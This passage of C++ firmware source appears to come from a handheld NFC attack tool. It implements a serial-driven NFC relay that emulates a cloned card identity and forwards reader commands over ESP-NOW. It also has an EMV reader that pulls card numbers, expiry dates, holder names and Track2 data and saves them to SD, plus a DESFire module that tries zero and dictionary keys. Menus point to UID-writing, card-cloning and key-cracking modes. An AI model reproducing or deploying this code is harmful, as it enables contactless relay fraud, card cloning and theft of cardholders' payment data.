    if (flen < 1) { Serial.println("[nfcb] bad hex"); }
    else calypso::dbg_experiment("RAW", 0x00, 0xFF, 0x01, 0x00, 10, frame, flen, 1000);
  }

  calypso::caly_isob_end();
  Serial.println("== nfcb: done ==");
}

// =============== Headless NFC relay/emulation serial console ===============
// Byte-exact port of V1's serial-driven relay launchers (ino:51861-51921) +
// the `relaylog [clear]` reader (ino:3675/3686). V1 drove these over USB with
// four separate serial commands (relayb / vcard<N> / relaystop / relaylog) and
// a background loop()-launch (g_launch/g_relay_active) so a *second* serial
// command (relaystop) could flip g_relay_stop while serial_relay_B() ran.
//
// V2's kernel is cooperative and single-threaded: while relaySerialConsole()
// blocks in the relay loop, the kernel's own serial reader is NOT running, so it
// can never dispatch a concurrent `relaystop`. The faithful adaptation (asked for
// in the port spec) is for the blocking loop to own the serial line and poll it
// itself for a `relaystop` line — relayPumpStop() below. Everything printed to
// Serial is identical, byte-for-byte, to V1 (`[SER] relayB:` / `[SER] vcardA:` /
// `[RELAYLOG]` text). Reuses the EXISTING nfc_hat rly_*/emul_*(via the v1_shim
// nfc_emul_* aliases)/vcard_*/relay_service_iblock primitives — the relay state
// machine is NOT reimplemented here.
//
// Dispatch (rawArgs):  ""|"b" -> relayB   "stop" -> raise stop flag
//                      "log"|"log clear" -> relay log   "vcard<N>" -> VirtCard A N
static volatile bool g_relay_stop = false;   // V1 g_relay_stop; raised by relayPumpStop()
static String        g_relay_rx;             // partial serial line while a loop owns Serial

// Non-blocking: drain Serial; a full line reading "relaystop" raises g_relay_stop.
// This is how V1's `relaystop` path reaches the blocking loops under V2's kernel.
static void relayPumpStop() {
  while (Serial.available()) {
    char c = (char)Serial.read();
    if (c == '\n' || c == '\r') {
      g_relay_rx.trim();
      if (g_relay_rx == "relaystop") g_relay_stop = true;
      g_relay_rx = "";
    } else {
      g_relay_rx += c;
      if (g_relay_rx.length() > 40) g_relay_rx = "";   // runaway guard
    }
  }
}

// V1 serial_relay_B() (ino:51867). Side-B relay: open HAT, bring up ESP-NOW, wait
// for A's IDENT (60s timeout), arm the passive target with the cloned identity,
// answer RATS with the emul ATS, re-arm on identity change, relay each I-block.
// BLOCKING; exits on a `relaystop` serial line (V1 exited on g_relay_stop).
static void relaySerial_B() {
  using namespace nfc_hat;
  g_relay_stop = false; g_relay_rx = "";
  if (!nfc_open()) { Serial.println("[SER] relayB: no Cap NFC HAT"); return; }
  if (!rly_begin()) { Serial.println("[SER] relayB: ESP-NOW init fail"); nfc_close(); return; }
  Serial.println("[SER] relayB: waiting IDENT from A...");
  unsigned long t0 = millis();
  while (!rly_ident_ready && !g_relay_stop) {
    relayPumpStop(); delay(10);
    if (millis() - t0 > 60000) { Serial.println("[SER] relayB: IDENT timeout"); rly_end(); nfc_close(); return; }
  }
  if (g_relay_stop) { rly_end(); nfc_close(); return; }
  nfc_emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak);
  uint8_t ats_use[64]; int ats_use_len = nfc_build_emul_ats(ats_use);
  uint8_t cur_uid[10]; uint8_t cur_ulen = rly_uid_len; memcpy(cur_uid, rly_uid, rly_uid_len);
  Serial.printf("[SER] relayB: armed, uid_len=%d sak=%02X ats=%dB\n", rly_uid_len, rly_sak, ats_use_len);
  uint8_t frame[320]; uint8_t seq = 0; int relayed = 0;
  while (!g_relay_stop) {
    if (rly_ident_ready && (rly_uid_len != cur_ulen || memcmp(rly_uid, cur_uid, rly_uid_len) != 0)) {
      cur_ulen = rly_uid_len; memcpy(cur_uid, rly_uid, rly_uid_len);
      nfc_emul_start(rly_uid, rly_uid_len, rly_atqa, rly_sak);
      ats_use_len = nfc_build_emul_ats(ats_use);
      Serial.println("[SER] relayB: re-armed (identity changed)");
    }
    uint8_t irq = 0; int n = nfc_emul_poll(frame, sizeof(frame), 100, &irq);
    if (n > 0) {
      uint8_t pcb = frame[0];
      if (pcb == 0xE0) { g_reader_fsd = fsd_from_fsdi(n >= 2 ? (frame[1] >> 4) : 8); nfc_emul_tx(ats_use, ats_use_len); Serial.printf("[SER] relayB: RATS fsd=%d\n", g_reader_fsd); }
      else if (pcb == 0xC2) { uint8_t d = 0xC2; nfc_emul_tx(&d, 1); }
      else if ((pcb & 0xE2) == 0x02) {   // I-block: reader-chaining + relay + response-chaining + latency
        relay_service_iblock(frame, n, &seq, &relayed, nullptr);
      }
    }
    relayPumpStop();
  }
  nfc_emul_stop(); rly_end(); nfc_close();
  Serial.println("[SER] relayB: stopped");
}

// V1 serial_vcard_A() (ino:51904). Synthetic VirtCard A (no HAT): floods IDENT and
// answers each relayed APDU from the vcard profile table. BLOCKING; `relaystop` stops.
static void relaySerial_vcard(int prof) {
  using namespace nfc_hat;
  g_relay_stop = false; g_relay_rx = "";
  if (!rly_begin()) { Serial.println("[SER] vcardA: ESP-NOW init fail"); return; }
  uint8_t ident[80]; int ii = vcard_ident(prof, ident);
  Serial.printf("[SER] vcardA: profile=%s\n", vcard_name(prof));
  unsigned long last_ident = 0; int served = 0;
  while (!g_relay_stop) {
    if (millis() - last_ident > 400) { rly_send(RLY_T_IDENT, 0, ident, ii); last_ident = millis(); }
    if (rly_req_ready) {
      uint8_t sq = rly_req_seq; rly_req_ready = false;
      uint8_t resp[600]; int rlen = vcard_response(prof, rly_req, rly_req_len, resp);
      rly_send(RLY_T_RESP, sq, resp, rlen); served++;
      Serial.printf("[SER] vcardA: req=%d -> resp=%d (served %d)\n", rly_req_len, rlen, served);
    }
    relayPumpStop(); delay(2);
  }
  rly_end();
  Serial.println("[SER] vcardA: stopped");
}

// V1 relaylog handlers (ino:3675 clear / 3686 show). Reads the relay-session log
// written by rlog_flush_sd() (V2 path /evil/nfc/relay_log.txt). Serial output is
// byte-for-byte V1's "[RELAYLOG]" text.
static void relaySerial_log(bool clear) {
  const char* path = "/evil/nfc/relay_log.txt";
  if (clear) { storage().remove(path); Serial.println("[RELAYLOG] cleared"); return; }
  fs::File f = storage().open(path, "r", false);
  if (!f) { Serial.println("[RELAYLOG] no file (press BACK after the test to write)"); return; }
  Serial.printf("[RELAYLOG] === %d bytes ===\n", (int)f.size());
  uint8_t buf[256]; int n;
  while ((n = f.read(buf, sizeof(buf))) > 0) { Serial.write(buf, n); Serial.flush(); }
  f.close();
  Serial.println("\n[RELAYLOG] === end ===");
}

// Single evil:: entry point the kernel dispatches the four V1 relay commands to.
// Defined at evil:: scope (same pattern as nfcSerialConsole / calypsoSerialConsole /
// st25SerialConsole) so the kernel forward-declares and calls it without pulling in
// this whole header.
void relaySerialConsole(const String& rawArgs) {
  String a = rawArgs; a.trim();
  if (a.startsWith("vcard")) { relaySerial_vcard(a.substring(5).toInt()); return; }  // vcard<N>
  if (a == "stop")      { g_relay_stop = true; return; }                             // relaystop
  if (a == "log")       { relaySerial_log(false); return; }                          // relaylog
  if (a == "log clear") { relaySerial_log(true);  return; }                          // relaylog clear
  relaySerial_B();                                                                   // "" | "b" -> relayb
}

// ===================== module =====================
class CapNfcModule : public Module {
 public:
  const char* name() const override { return "Cap NFC"; }
#if defined(BOARD_PAPERMONO)
  uint32_t    caps() const override { return CAP_SD; }   // the reader is on the board, no HAT needed
#else
  uint32_t    caps() const override { return CAP_HAT_BUS | CAP_SD; }
#endif
  uint16_t    heapBudgetK() const override { return 16; }

  bool enter(Context& ctx) override {
    using namespace nfc_hat;
    Display& d = ctx.display;
    W = d.width(); H = d.height();   // live screen dims: W/H-anchored geometry fits any panel
    // The HAT SPI bus (SCLK40/MISO39/MOSI14) shares the Cardputer SD bus. The full 8bpp
    // auto-buffer canvas (~32K) can hold the largest free block and starve the SPI DMA /
    // chip init, presenting as a freeze on entry. Drop the canvas first (V1 had none here);
    // same class of fix as bleInit() dropping it before the BLE controller comes up.
    Serial.println("[CAPNFC] enter: drop canvas");
    d.setAutoBuffer(false);
    d.endBuffer();
    d.clear(color::Black);
    d.setText(0xFC00, color::Black, lay::body(d));
    d.text(lay::px(d, 10), lay::px(d, 50), "Opening Cap NFC...");
    d.flush();
    Serial.println("[CAPNFC] enter: open()");
    hatOk_ = open();
    Serial.printf("[CAPNFC] enter: open()=%d\n", (int)hatOk_);
    mfBlocks_ = (uint8_t(*)[16])malloc(256 * 16);
    ulBuf_ = (uint8_t*)malloc(231 * 4);
    sel_ = 0; state_ = hatOk_ ? MENU : NOHAT;
    dirty_ = true;
    return true;
  }

  Tick loop(Context& ctx) override {
    using namespace nfc_hat;
    // Write NDEF's field entry toggles text mode itself (per field) via kbdInput;
    // the menu and every scan/read/emul sub-mode keep arrow-cluster nav.
    board().input->setTextMode(false);
    if (state_ == NOHAT) {
      if (dirty_) { drawNoHat(ctx); dirty_ = false; }
      if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) return Tick::DONE;
      return Tick::CONTINUE;
    }
    if (state_ == MENU) {
      switch (ctx.nav) {
        case Nav::BACK: return Tick::DONE;
        case Nav::UP:   sel_ = (sel_ - 1 + kItems) % kItems; dirty_ = true; break;
        case Nav::DOWN: sel_ = (sel_ + 1) % kItems;          dirty_ = true; break;
        case Nav::SELECT:
          // Reset the ST25R3916 to a clean ISO14443-A reader state before EVERY sub-mode launch.
          // A prior mode may have left the chip in FeliCa / ISO-B / ISO15693 / emulation mode, so
          // the next mode's activate() (NFC-A) silently failed until you exited Cap NFC entirely and
          // re-entered (open() re-inits). The serial console already does this per command; mirror it
          // here so launching another NFC feature works without leaving the menu. (hatOk_ -> open.)
          if (hatOk_) nfcv_restore_isoa();
          if (sel_ == 0)       { state_ = READ;   readPollDiv_ = 0; dirty_ = true; }   // Read Tag
          else if (sel_ == 1)  { state_ = SAVED;  dirty_ = true; }   // Saved Tags (SD browser)
          else if (sel_ == 7)  { state_ = UL;     dirty_ = true; mfStarted_ = false; }  // Ultralight/NTAG
          else if (sel_ == 8)  { state_ = VFB;    dirty_ = true; subDone_ = false; }    // ISO-V/F/B Scan
          else if (sel_ == 11) { state_ = AMIIBO; dirty_ = true; subDone_ = false; }    // Amiibo
          else if (sel_ == 13) { state_ = ST25;   dirty_ = true; subDone_ = false; }    // ST25TB
          else if (sel_ == 3)  { state_ = WNDEF;  dirty_ = true; subDone_ = false; input_[0]=0; }  // Write NDEF
          else if (sel_ == 4)  { state_ = WCLONE; dirty_ = true; subDone_ = false; }    // Write Clone
          else if (sel_ == 5)  { state_ = WUID;   dirty_ = true; subDone_ = false; }    // Write UID
          else if (sel_ == 10) { state_ = MFKEY;  dirty_ = true; subDone_ = false; }    // mfkey
          else if (sel_ == 2)  { state_ = EMV;     dirty_ = true; subDone_ = false; }   // EMV Reader
          else if (sel_ == 9)  { state_ = DESFIRE; dirty_ = true; subDone_ = false; }   // DESFire
          else if (sel_ == 12) { state_ = CALYPSO; dirty_ = true; subDone_ = false; }   // Calypso
          else if (sel_ == 6)  { state_ = RELAY;   dirty_ = true; subDone_ = false; }   // Relay/Emul
          else                 { state_ = DEFER;  dirty_ = true; }  // others: deferred notice
          break;
        default: break;
      }
      // Only redraw the menu while we are STILL in MENU. A SELECT that switched to a
      // sub-state (READ, SAVED, ...) also set dirty_: consuming it here left the stale
      // menu on screen and the sub-state's own entry draw (e.g. drawScan's "Place tag on
      // reader...") never ran until a card appeared. Keep dirty_ for the sub-state.
      if (dirty_ && state_ == MENU) { drawMenu(ctx); dirty_ = false; }
      return Tick::CONTINUE;
    }
    if (state_ == DEFER) {
      if (dirty_) { drawDefer(ctx); dirty_ = false; }
      if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) { state_ = MENU; dirty_ = true; }
      return Tick::CONTINUE;
    }
    if (state_ == WUID)   return modeWriteUid(ctx);     // V1 mode 6: saved dump -> UID (multi-method)
    if (state_ == WCLONE) return modeWriteClone(ctx);   // V1 mode 5: saved dump -> magic/encrypted
    if (state_ == WNDEF) return modeWriteNdef(ctx);
    if (state_ == MFKEY) return modeMfkey(ctx);
    // READ: scan + identify
    if (state_ == READ) {
      if (dirty_) { drawScan(ctx); dirty_ = false; }
      if (ctx.nav == Nav::BACK) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      CardInfo c = activate();
      // V1 Read Tag auto-analysis: on activation, read UL pages + parse NDEF, or
      // run the MIFARE Classic dictionary read-all, BEFORE showing the analysis
      // screen (ino:53144-53165). V2 previously showed only UID/ATQA/SAK/Type.
      // "Do all the work": dispatch to the full decoder for the detected tech so
      // Read Tag decodes the CONTENT directly (user: NTAG content / EMV like the
      // EMV Reader), instead of only the generic UID/type card.
      if (c.valid) {
        card_ = c;
        readPollDiv_ = 0;
        if (c.sak & 0x20) {          // ISO14443-4 (EMV / smartcard) -> full EMV decode (== EMV Reader)
          state_ = EMV; subDone_ = false; dirty_ = true;
        } else {                     // NTAG/Ultralight (page read + NDEF URL/tel/mailto/Text decode) and
          analyzeTag(ctx); state_ = FOUND; dirty_ = true;   // MIFARE Classic (read-all) -> identify on FOUND
        }
      } else {
        // Interleave a FeliCa (NFC-F) poll every 3rd miss so Read Tag also detects Aime / FeliCa cards.
        if (++readPollDiv_ >= 3) {
          readPollDiv_ = 0;
          if (felica_poll(felicaIdm_, felicaPmm_, &felicaSc_)) {
            felicaBlocksOk_ = 0;
            if (felicaSc_ == 0x88B4 || felicaSc_ == 0) {
              felicaBlocksOk_ = felica_dump_lites(felicaIdm_, felicaBlocks_, FELICA_LITES_MAX_BLOCKS, &felicaSc_);
            }
            state_ = FOUND_FELICA;
            dirty_ = true;
            return Tick::CONTINUE;
          }
        } else {
          delay(60);
        }
      }
      return Tick::CONTINUE;
    }
    if (state_ == FOUND) {
      if (dirty_) { drawFound(ctx); dirty_ = false; }
      // V1 analysis screen keys (ino:53204-53303): ENTER=Save (per-tag .txt),
      // F=.nfc Flipper export, E=Emulate UID (120s target), BACK=Rescan.
      if (ctx.nav == Nav::BACK)   { state_ = READ; readPollDiv_ = 0; dirty_ = true; return Tick::CONTINUE; }   // rescan
      if (ctx.nav == Nav::SELECT) { saveTag(ctx); return Tick::CONTINUE; }                   // ENTER = save tag file
      if (ctx.key == 'e' || ctx.key == 'E' || ctx.nav == Nav::UP) {   // UP = Nav alias for 'E' (keyboard-less devices; SELECT=save/BACK=rescan are taken)
        emulateUid(ctx, card_.uid, card_.uid_len, card_.atqa, card_.sak, true);
        state_ = READ; readPollDiv_ = 0; dirty_ = true; return Tick::CONTINUE;                                 // E = emulate, then rescan
      }
      if (ctx.key == 'f' || ctx.key == 'F' || ctx.nav == Nav::DOWN) { exportFlipperFound(ctx); return Tick::CONTINUE; }  // F / DOWN (Nav alias) = .nfc export
      return Tick::CONTINUE;
    }
    if (state_ == FOUND_FELICA) {
      if (dirty_) { drawFoundFelica(ctx); dirty_ = false; }
      if (ctx.nav == Nav::BACK)   { state_ = READ; readPollDiv_ = 0; dirty_ = true; return Tick::CONTINUE; }
      if (ctx.nav == Nav::SELECT) { saveFelicaTag(ctx); return Tick::CONTINUE; }
      if (ctx.key == 'e' || ctx.key == 'E' || ctx.nav == Nav::UP) {
        emulateFelica(ctx, felicaIdm_, felicaPmm_, felicaSc_, felicaBlocks_, FELICA_LITES_MAX_BLOCKS, felicaBlocksOk_);
        state_ = READ; readPollDiv_ = 0; dirty_ = true;
        return Tick::CONTINUE;
      }
      if (ctx.key == 'f' || ctx.key == 'F' || ctx.nav == Nav::DOWN) { exportFlipperFelica(ctx); return Tick::CONTINUE; }
      return Tick::CONTINUE;
    }
    if (state_ == SAVED)  return modeSaved(ctx);
    if (state_ == MIFARE) return modeMifare(ctx);
    if (state_ == UL)     return modeUl(ctx);
    if (state_ == VFB)    return modeVfb(ctx);
    if (state_ == ST25)   return modeSt25(ctx);
    if (state_ == AMIIBO) return modeAmiibo(ctx);
    if (state_ == EMV)    return modeEmv(ctx);
    if (state_ == DESFIRE) return modeDesfire(ctx);
    if (state_ == CALYPSO) return modeCalypso(ctx);
    if (state_ == RELAY)   return modeRelay(ctx);
    return Tick::CONTINUE;
  }

  // ISO-V/F/B Scan (V1 mode 9 ino:55080): poll ISO14443-B (REQB), FeliCa (Polling)
  // and ISO15693 (Inventory) each ENTER, and show all three lines together. NFC-V
  // inventory is NFCV_PENDING in V1 too (ST25R3916 subcarrier-STREAM RX is a HW
  // follow-up), so ISO-V always reads "none"; the reader (NFC-A) is restored after.
  Tick modeVfb(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (ctx.nav == Nav::BACK) { nfcv_restore_isoa(); cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    if (subDone_ && ctx.nav != Nav::SELECT) return Tick::CONTINUE;
    subDone_ = true;
    uint8_t pupi[4], idm[8], pmm[8], viso[8]; uint16_t sc = 0;
    bool b = isob_poll(pupi);
    bool f = felica_poll(idm, pmm, &sc);
    bool v = iso15693_inventory(viso);   // V1 ISO15693 inventory attempt (stream-mode; often empty on HW)
    d.clear(color::Black);
    d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "ISO-V/F/B Scan");
    int y = 20; char l[48];
    // ISO-B
    d.setText(color::Cyan, color::Black, 1.0f); d.text(4, y, "ISO-B:");
    if (b) { d.setText(color::Green, color::Black, 1.0f);
      snprintf(l, sizeof l, "PUPI %02X%02X%02X%02X", pupi[0], pupi[1], pupi[2], pupi[3]); d.text(58, y, l); }
    else   { d.setText(color::DarkGray, color::Black, 1.0f); d.text(58, y, "none"); }
    y += 16;
    // FeliCa
    d.setText(color::Cyan, color::Black, 1.0f); d.text(4, y, "FeliCa:");
    if (f) { d.setText(color::Green, color::Black, 1.0f);
      String s = "IDm "; char bb[4]; for (int i = 0; i < 8; i++) { snprintf(bb, sizeof bb, "%02X", idm[i]); s += bb; }
      d.text(58, y, s.c_str()); }
    else   { d.setText(color::DarkGray, color::Black, 1.0f); d.text(58, y, "none"); }
    y += 16;
    if (f) { d.setText(color::Green, color::Black, 1.0f);
      String s = "PMm "; char bb[4]; for (int i = 0; i < 8; i++) { snprintf(bb, sizeof bb, "%02X", pmm[i]); s += bb; }
      d.text(58, y, s.c_str()); y += 16;
      if (sc) { snprintf(l, sizeof l, "SC  %04X", sc); d.text(58, y, l); y += 16; } }
    // ISO-V (ISO15693 inventory; UID shown MSB-first)
    d.setText(color::Cyan, color::Black, 1.0f); d.text(4, y, "ISO-V:");
    if (v) { d.setText(color::Green, color::Black, 1.0f);
      String s = "UID "; char bb[4]; for (int i = 0; i < 8; i++) { snprintf(bb, sizeof bb, "%02X", viso[i]); s += bb; }
      d.text(58, y, s.c_str()); }
    else   { d.setText(color::DarkGray, color::Black, 1.0f); d.text(58, y, "none"); }
    nfcv_restore_isoa();   // belt-and-suspenders: back to the NFC-A reader
    d.setText(0x5AEB, color::Black, 1.0f); d.text(4, H - 12, "ENT=rescan BACK=menu");
    d.flush();
    return Tick::CONTINUE;
  }

  // ST25TB: ISO-B Initiate/Select/Get-UID, dump blocks 0..15 to SD.
  // EMV: activate -> RATS (ISO-DEP) -> full nfc_read_emv -> show card type/PAN/expiry.
  Tick modeEmv(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (ctx.nav == Nav::BACK) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    if (subDone_ && ctx.nav != Nav::SELECT) return Tick::CONTINUE;
    subDone_ = true;
    // Wait for a card like Read Tag (blocking poll until a card appears, BACK cancels) instead of a
    // one-shot read that gave "No card on reader" if nothing was present the instant you entered.
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "EMV Reader");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(14, 55, "Place card on reader...");
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=cancel"); d.flush();
    CardInfo c = {};
    while (!c.valid) {
      board().input->update();
      if (board().input->next() == Nav::BACK) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      c = activate(); if (!c.valid) delay(150);
    }
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "EMV Reader");
    int y = 24; char l[48];
    if (!(c.sak & 0x20)){ d.setText(color::Yellow, color::Black, 1.0f); d.text(6, y, "Not ISO-DEP (no 14443-4)"); }
    else {
      uint8_t rats[2] = {0xE0, 0x80}; int rl; transceive(rats, 2, &rl, 200);
      EmvCard e = nfc_read_emv();
      if (e.pan[0] == 0 && !e.valid) { d.setText(color::Yellow, color::Black, 1.0f); d.text(6, y, "EMV read failed"); }
      else {
        // Full field set, mirroring V1 ino:53598-53668 (packed to the 135px screen).
        d.setText(0xFC00, color::Black, 1.0f); d.text(6, y, e.app_label[0] ? e.app_label : (e.card_type[0] ? e.card_type : "EMV")); y += 13;
        d.setText(color::Green, color::Black, 1.0f); d.text(6, y, e.pan); y += 12;
        if (e.expiry[0]) { d.setText(0xBDF7, color::Black, 1.0f);
          snprintf(l, sizeof l, "Exp: %s%s%s", e.expiry, e.effective[0] ? "  Active: " : "", e.effective); d.text(6, y, l); y += 11; }
        if (e.holder[0] && strcmp(e.holder, "/") && strcmp(e.holder, " /") && strcmp(e.holder, "  /")) {
          d.setText(0xBDF7, color::Black, 1.0f); d.text(6, y, e.holder); y += 11; }
        if (e.country_code || e.currency_code) { d.setText(0x7BEF, color::Black, 1.0f);
          if (e.country_code && e.currency_code) snprintf(l, sizeof l, "%s - %s", emv_country_name(e.country_code), emv_currency_name(e.currency_code));
          else if (e.country_code)               snprintf(l, sizeof l, "%s", emv_country_name(e.country_code));
          else                                    snprintf(l, sizeof l, "%s", emv_currency_name(e.currency_code));
          d.text(6, y, l); y += 11; }
        if (e.track2[0]) { d.setText(color::Cyan, color::Black, 1.0f); d.text(6, y, e.track2); y += 11; }
        if (e.atc || e.pin_tries) { d.setText(0x7BEF, color::Black, 1.0f); int p = 0; l[0] = 0;
          if (e.atc) p += snprintf(l + p, sizeof(l) - p, "Tx:%d", e.atc);
          if (e.pin_tries) p += snprintf(l + p, sizeof(l) - p, "  PIN:%d left", e.pin_tries);
          if (e.language[0]) p += snprintf(l + p, sizeof(l) - p, "  Lang:%s", e.language);
          d.text(6, y, l); y += 11; }
        if (e.auth_method[0]) { d.setText(0xFC00, color::Black, 1.0f); snprintf(l, sizeof l, "Auth:%s", e.auth_method); d.text(6, y, l); y += 11; }
        if (e.usage[0]) { d.setText(color::DarkGreen, color::Black, 1.0f); snprintf(l, sizeof l, "Use:%s", e.usage); d.text(6, y, l); y += 11; }
        char np[52]; snprintf(np, sizeof np, "/evil/nfc/emv_%lu.txt", millis());
        String dump = "Type: EMV\n";
        if (e.app_label[0]) { dump += "App: "; dump += e.app_label; dump += "\n"; }
        if (e.card_type[0]) { dump += "CardType: "; dump += e.card_type; dump += "\n"; }
        if (e.pan[0])       { dump += "PAN: "; dump += e.pan; dump += "\n"; }
        if (e.expiry[0])    { dump += "Expiry: "; dump += e.expiry; dump += "\n"; }
        if (e.effective[0]) { dump += "Effective: "; dump += e.effective; dump += "\n"; }
        if (e.holder[0])    { dump += "Holder: "; dump += e.holder; dump += "\n"; }
        if (e.aid_hex[0])   { dump += "AID: "; dump += e.aid_hex; dump += "\n"; }
        if (e.country_code) { dump += "Country: "; dump += emv_country_name(e.country_code); dump += "\n"; }
        if (e.currency_code){ dump += "Currency: "; dump += emv_currency_name(e.currency_code); dump += "\n"; }
        if (e.language[0])  { dump += "Language: "; dump += e.language; dump += "\n"; }
        if (e.track2[0])    { dump += "Track2: "; dump += e.track2; dump += "\n"; }
        if (e.atc)          { dump += "ATC: "; dump += String(e.atc); dump += "\n"; }
        if (e.pin_tries)    { dump += "PINtries: "; dump += String(e.pin_tries); dump += "\n"; }
        if (e.auth_method[0]){ dump += "Auth: "; dump += e.auth_method; dump += "\n"; }
        if (e.usage[0])     { dump += "Usage: "; dump += e.usage; dump += "\n"; }
        storage().writeText(np, dump.c_str());
      }
    }
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(6, H - 12, "ENTER=rescan  BACK");
    d.flush();
    return Tick::CONTINUE;
  }

  // DESFire (V1 mode 10 ino:55148): native-command enumeration over the vendored
  // df_* helpers (nfc_desfire.h) — GET_VERSION, PICC key-settings + zero-key auth
  // DES/AES + SD AES dictionary (/evil/nfc/desfire_keys.txt), then every app, its
  // files, settings and (free-read) content. Report shown in a scrollable viewer.
  Tick modeDesfire(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "DESFire");
    d.setText(color::Yellow, color::Black, 1.0f); d.text(20, 55, "Hold a card close...");
    d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, "BACK=menu"); d.flush();

    std::vector<String> lines; bool got = false;
    while (!got) {
      board().input->update(); if (board().input->next() == Nav::BACK) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      NfcCardInfo card = activate();
      if (!card.valid || !(card.sak & 0x20)) { delay(80); continue; }

      nfc_i_block_num = 0;
      uint8_t rats[2] = {0xE0, 0x80}; int rl = 0;
      uint8_t* ats = transceive(rats, 2, &rl, 50);
      if (!ats || rl <= 0) { delay(120); continue; }

      uint8_t ver[32]; int vl = df_get_version(ver);
      if (vl < 7) { lines.push_back("Not a DESFire?"); lines.push_back("GET_VERSION KO"); got = true; break; }
      got = true;

      char b[48];
      lines.push_back(String("== DESFire =="));
      snprintf(b, sizeof(b), "HW v%d.%d proto %02X", ver[3], ver[4], ver[6]); lines.push_back(b);
      { int code = ver[5]; int approx = 1 << (code >> 1);
        snprintf(b, sizeof(b), "Storage ~%dB (%02X)", approx, code); lines.push_back(b); }
      if (vl >= 21) { String uid = "UID "; for (int i = 14; i < 21; i++) { snprintf(b, sizeof(b), "%02X", ver[i]); uid += b; } lines.push_back(uid); }
      if (vl >= 28) { snprintf(b, sizeof(b), "Prod semaine %02X/%02X", ver[26], ver[27]); lines.push_back(b); }

      // Master app (000000): key settings + auth zero key + SD AES dict
      uint8_t aid0[3] = {0, 0, 0};
      df_select_app(aid0);
      { uint8_t ks[8]; int ksl = 0;
        int st = df_cmd(DF_CMD_GET_KEY_SETTINGS, NULL, 0, ks, sizeof(ks), &ksl, 200);
        if (st == DF_ST_OK && ksl >= 2) { snprintf(b, sizeof(b), "PICC keyset %02X nk=%d", ks[0], ks[1] & 0x0F); lines.push_back(b); } }
      bool m_aes = df_auth_aes(0, DF_KEY_ZERO16, NULL);
      bool m_des = false;
      if (!m_aes) { df_select_app(aid0); m_des = df_auth_des(0, DF_KEY_ZERO8, 8); }
      lines.push_back(String("PICC key0 zero: ") + (m_aes ? "AES OK" : (m_des ? "DES OK" : "no")));

      if (!m_aes) {
        File kf = evilFS().open("/evil/nfc/desfire_keys.txt", FILE_READ);
        if (kf) {
          int tried = 0;
          while (kf.available() && tried < 64 && !m_aes) {
            String ln = kf.readStringUntil('\n'); ln.trim();
            if (ln.length() < 32) continue;
            uint8_t key[16];
            for (int i = 0; i < 16; i++) key[i] = (uint8_t)strtol(ln.substring(i*2, i*2+2).c_str(), NULL, 16);
            tried++;
            df_select_app(aid0);
            if (df_auth_aes(0, key, NULL)) { m_aes = true; lines.push_back(String("PICC key0 DICT AES OK (#") + tried + ")"); }
          }
          kf.close();
          if (!m_aes) lines.push_back(String("Dict AES: ") + tried + " essais, non");
        }
      }

      // Applications
      uint8_t aids[3*28]; int napp = df_get_app_ids(aids, sizeof(aids));
      if (napp < 0) { lines.push_back("GET_APP_IDS KO"); }
      else {
        snprintf(b, sizeof(b), "-- %d application(s) --", napp); lines.push_back(b);
        for (int a = 0; a < napp && a < 12; a++) {
          uint8_t* aid = aids + a*3;
          snprintf(b, sizeof(b), "AID %02X%02X%02X", aid[2], aid[1], aid[0]); lines.push_back(b);
          if (df_select_app(aid) != DF_ST_OK) { lines.push_back("  select KO"); continue; }
          bool a_aes = df_auth_aes(0, DF_KEY_ZERO16, NULL);
          if (a_aes) lines.push_back("  key0 zero: AES OK");
          df_select_app(aid);
          uint8_t fids[32]; int nf = df_get_file_ids(fids, sizeof(fids));
          if (nf < 0) { lines.push_back("  GetFileIDs KO"); continue; }
          snprintf(b, sizeof(b), "  %d file(s)", nf); lines.push_back(b);
          for (int f = 0; f < nf && f < 16; f++) {
            uint8_t fs[24]; int fsl = df_get_file_settings(fids[f], fs, sizeof(fs));
            if (fsl >= 2) {
              snprintf(b, sizeof(b), "  f%02X type%d cm%d", fids[f], fs[0], fs[1] & 3); lines.push_back(b);
              uint8_t fdata[32];
              if (fs[0] == 0 || fs[0] == 1) {              // data standard/backup
                uint32_t sz = (uint32_t)fs[4] | ((uint32_t)fs[5] << 8) | ((uint32_t)fs[6] << 16);
                uint32_t rln = sz < 24 ? sz : 24; if (rln == 0) rln = 16;
                int rd = df_read_data(fids[f], 0, rln, fdata, sizeof(fdata));
                if (rd > 0) { int pos = snprintf(b, sizeof(b), "   =");
                  for (int k = 0; k < rd && k < 10; k++) pos += snprintf(b + pos, sizeof(b) - pos, "%02X", fdata[k]); lines.push_back(b); }
                else lines.push_back("   (read denied)");
              } else if (fs[0] == 2) {                     // value
                int32_t v;
                if (df_get_value(fids[f], &v) == 0) { snprintf(b, sizeof(b), "   value=%ld", (long)v); lines.push_back(b); }
                else lines.push_back("   (value denied)");
